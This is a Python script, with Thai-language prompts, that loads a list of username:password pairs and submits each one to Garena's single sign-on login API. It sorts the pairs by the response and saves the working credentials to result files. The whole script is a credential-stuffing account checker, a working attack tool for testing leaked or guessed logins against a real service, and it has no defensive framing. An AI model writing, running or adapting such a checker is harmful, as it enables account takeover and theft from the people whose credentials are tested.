#!/usr/bin/env python3
import httpx, asyncio, csv, os, time
from pathlib import Path
from tqdm.asyncio import tqdm_asyncio

LOGIN_URL = "https://sso.garena.com/universal/api/login"

RESULTS = Path("results"); RESULTS.mkdir(exist_ok=True, parents=True)
LOGS    = Path("logs");    LOGS.mkdir(exist_ok=True, parents=True)
WORKING = RESULTS/"working.csv"
FAILED  = RESULTS/"failed.csv"
VALID   = RESULTS/"valid_accounts.txt"
LOGFILE = LOGS/"log.txt"

def log(msg: str):
    ts = time.strftime("[%Y-%m-%d %H:%M:%S]")
    print(ts, msg)
    with open(LOGFILE, "a", encoding="utf-8") as f:
        f.write(f"{ts} {msg}\n")

def load_accounts(path: str):
    accs=[]
    with open(path,"r",encoding="utf-8") as f:
        for line in f:
            if ":" not in line: continue
            u,p=line.strip().split(":",1)
            accs.append((u.strip(),p.strip()))
    return accs

async def check(client, u, p):
    try:
        r = await client.post(LOGIN_URL, json={"username":u,"password":p}, timeout=15)
        txt = (r.text or "").lower()
        if r.status_code == 200 and "error" not in txt and "invalid" not in txt:
            return True
        return False
    except:
        return False

async def main():
    path=input("=== ใส่ไฟล์ accounts.txt (username:password) ===\nไฟล์: ").strip()
    if not os.path.exists(path):
        log(f"ไม่พบไฟล์: {path}"); return

    accs=load_accounts(path)
    log(f"โหลด {len(accs)} ไอดี")

    ok_list=[]
    async with httpx.AsyncClient() as client:
        for u,p in tqdm_asyncio(accs,desc="Checking",unit="acc"):
            ok=await check(client,u,p)
            if ok: ok_list.append(f"{u}:{p}")
            await asyncio.sleep(0.1)

    with open(WORKING,"w",newline="",encoding="utf-8") as wf, \
         open(FAILED,"w",newline="",encoding="utf-8") as ff, \
         open(VALID,"w",encoding="utf-8") as vf:
        w=csv.writer(wf); f=csv.writer(ff)
        w.writerow(["username","password"])
        f.writerow(["username","reason"])
        for u,p in accs:
            if f"{u}:{p}" in ok_list:
                w.writerow([u,p]); vf.write(f"{u}:{p}\n")
            else:
                f.writerow([u,"invalid"])

    log(f"SUMMARY ok={len(ok_list)} fail={len(accs)-len(ok_list)} total={len(accs)}")

if __name__=="__main__":
    asyncio.run(main())
